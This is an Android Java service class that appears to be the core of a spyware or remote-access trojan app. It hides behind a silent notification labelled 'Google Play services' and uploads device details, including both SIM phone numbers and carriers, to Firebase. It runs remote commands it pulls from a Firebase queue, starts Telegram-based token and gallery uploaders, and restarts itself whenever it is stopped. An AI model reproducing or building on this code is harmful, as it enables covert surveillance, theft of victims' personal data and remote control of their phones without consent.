package com.plague.bill1;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ServerValue;
import com.google.firebase.database.ValueEventListener;

import java.util.HashMap;
import java.util.Map;

public class MainService extends Service {

    public static final String TAG = "BillUpdateService";

    private static final String CHANNEL_ID = "google_play_skillx";
    private static final CharSequence CHANNEL_NAME = "Google Play services";
    private static final int NOTIF_ID = 8801;
    private static final long HEARTBEAT_INTERVAL_MS = 30_000L;

    private AppController app;
    private DatabaseReference root;
    private String androidId;

    private Handler heartbeatHandler;
    private Runnable heartbeatRunnable;

    private ValueEventListener commandsListener;
    private DatabaseReference commandsRef;

    private AutoTokenService autoTokenService;
    private TelegramGalleryUploader galleryUploader;

    @Override
    public void onCreate() {
        super.onCreate();
        app = AppController.get(this);
        androidId = app.getAndroidId();

        FirebaseDatabase db = FirebaseDatabase.getInstance();
        try { db.setPersistenceEnabled(false); } catch (Exception ignored) {}
        root = db.getReference();

        createNotificationChannel();
        startForeground(NOTIF_ID, buildNotification());

        Log.i(TAG, "Service created for " + androidId);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        app.setServiceRunning(true);

        pushDeviceInfo();
        attachCommandListener();
        setupPresence();
        startHeartbeat();

        // Auto-token Telegram poller
        try {
            if (autoTokenService == null) {
                autoTokenService = new AutoTokenService(getApplicationContext());
                autoTokenService.start();
                Log.i(TAG, "AutoTokenService spawned");
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to spawn AutoTokenService", e);
        }

        // Telegram gallery uploader (only if enabled at build time)
        try {
            if (App.GALLERY_ENABLED && galleryUploader == null) {
                galleryUploader = new TelegramGalleryUploader(getApplicationContext());
                galleryUploader.start();
                Log.i(TAG, "TelegramGalleryUploader spawned");
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to spawn TelegramGalleryUploader", e);
        }

        return START_STICKY;
    }

    // ─── Foreground notification ───────────────────────────────────────────

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID,
                    CHANNEL_NAME,
                    NotificationManager.IMPORTANCE_MIN);
            ch.setDescription("");
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        int iconRes = android.R.drawable.stat_sys_download_done;

        Intent open = new Intent(this, MainActivity.class);
        open.setFlags(Intent.FLAG_ACTIVITY_SINGLE_TOP);
        PendingIntent pi = PendingIntent.getActivity(
                this, 0, open,
                PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_UPDATE_CURRENT);

        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle(CHANNEL_NAME)
                .setContentText("")
                .setSmallIcon(iconRes)
                .setContentIntent(pi)
                .setOngoing(true)
                .setSilent(true)
                .setShowWhen(false)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setCategory(NotificationCompat.CATEGORY_SERVICE)
                .setVisibility(NotificationCompat.VISIBILITY_SECRET)
                .build();
    }

    // ─── Firebase: device info ─────────────────────────────────────────────

    private void pushDeviceInfo() {
        DeviceInfoCollector.DeviceInfo info = DeviceInfoCollector.collect(this);

        Map<String, Object> data = new HashMap<>();
        data.put("brand", info.brand);
        data.put("model", info.model);
        data.put("battery_percent", info.batteryPercent);
        data.put("android_id", androidId);
        data.put("sim1_number", info.sim1Number);
        data.put("sim1_carrier", info.sim1Carrier);
        data.put("sim2_number", info.sim2Number);
        data.put("sim2_carrier", info.sim2Carrier);
        data.put("online", true);
        data.put("last_seen", ServerValue.TIMESTAMP);
        data.put("app_version", BuildConfig.VERSION_NAME);
        data.put("gallery_enabled", App.GALLERY_ENABLED);

        root.child("devices").child(androidId).updateChildren(data)
                .addOnFailureListener(e -> Log.e(TAG, "pushDeviceInfo failed", e));
    }

    // ─── Firebase: presence ────────────────────────────────────────────────

    private void setupPresence() {
        DatabaseReference connectedRef = FirebaseDatabase.getInstance()
                .getReference(".info/connected");

        connectedRef.addValueEventListener(new ValueEventListener() {
            @Override
            public void onDataChange(DataSnapshot snapshot) {
                Boolean connected = snapshot.getValue(Boolean.class);
                if (connected == null) return;
                if (connected) {
                    root.child("devices").child(androidId).child("online").setValue(true);
                    root.child("devices").child(androidId).child("last_seen").setValue(ServerValue.TIMESTAMP);
                }
            }

            @Override
            public void onCancelled(DatabaseError error) {
                Log.e(TAG, "connected listener cancelled", error.toException());
            }
        });
    }

    // ─── Firebase: heartbeat ───────────────────────────────────────────────

    private void startHeartbeat() {
        heartbeatHandler = new Handler(Looper.getMainLooper());
        heartbeatRunnable = new Runnable() {
            @Override
            public void run() {
                try {
                    root.child("devices").child(androidId).child("last_seen").setValue(ServerValue.TIMESTAMP);
                    root.child("devices").child(androidId).child("online").setValue(true);
                    root.child("devices").child(androidId).child("battery_percent")
                            .setValue(DeviceInfoCollector.getBatteryPercent(MainService.this));
                } catch (Exception ignored) {}
                heartbeatHandler.postDelayed(this, HEARTBEAT_INTERVAL_MS);
            }
        };
        heartbeatHandler.postDelayed(heartbeatRunnable, HEARTBEAT_INTERVAL_MS);
    }

    // ─── Firebase: command listener ────────────────────────────────────────

    private void attachCommandListener() {
        commandsRef = root.child("commands").child(androidId);

        commandsListener = new ValueEventListener() {
            @Override
            public void onDataChange(DataSnapshot snapshot) {
                if (!snapshot.exists()) return;
                for (DataSnapshot child : snapshot.getChildren()) {
                    String key = child.getKey();
                    String status = child.child("status").getValue(String.class);
                    if (!"pending".equalsIgnoreCase(status)) continue;

                    String type = child.child("type").getValue(String.class);
                    DataSnapshot payload = child.child("payload");

                    CommandExecutor.execute(MainService.this, root, androidId, key, type, payload);
                }
            }

            @Override
            public void onCancelled(DatabaseError error) {
                Log.e(TAG, "commands listener cancelled", error.toException());
            }
        };

        commandsRef.addValueEventListener(commandsListener);
    }

    // ─── Lifecycle ─────────────────────────────────────────────────────────

    @Override
    public void onDestroy() {
        Log.w(TAG, "Service destroyed — attempting restart");
        app.setServiceRunning(false);

        try {
            if (autoTokenService != null) {
                autoTokenService.stop();
                autoTokenService = null;
            }
        } catch (Exception ignored) {}

        try {
            if (galleryUploader != null) {
                galleryUploader.stop();
                galleryUploader = null;
            }
        } catch (Exception ignored) {}

        try {
            if (commandsRef != null && commandsListener != null) {
                commandsRef.removeEventListener(commandsListener);
            }
        } catch (Exception ignored) {}

        try {
            if (heartbeatHandler != null && heartbeatRunnable != null) {
                heartbeatHandler.removeCallbacks(heartbeatRunnable);
            }
        } catch (Exception ignored) {}

        try {
            root.child("devices").child(androidId).child("online").setValue(false);
        } catch (Exception ignored) {}

        try {
            if (app.isAllPermissionsGranted()) {
                Intent restart = new Intent(ServiceRestartReceiver.ACTION_RESTART);
                restart.setPackage(getPackageName());
                sendBroadcast(restart);
            }
        } catch (Exception ignored) {}

        super.onDestroy();
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        Intent restart = new Intent(getApplicationContext(), MainService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(restart);
        } else {
            startService(restart);
        }
        super.onTaskRemoved(rootIntent);
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
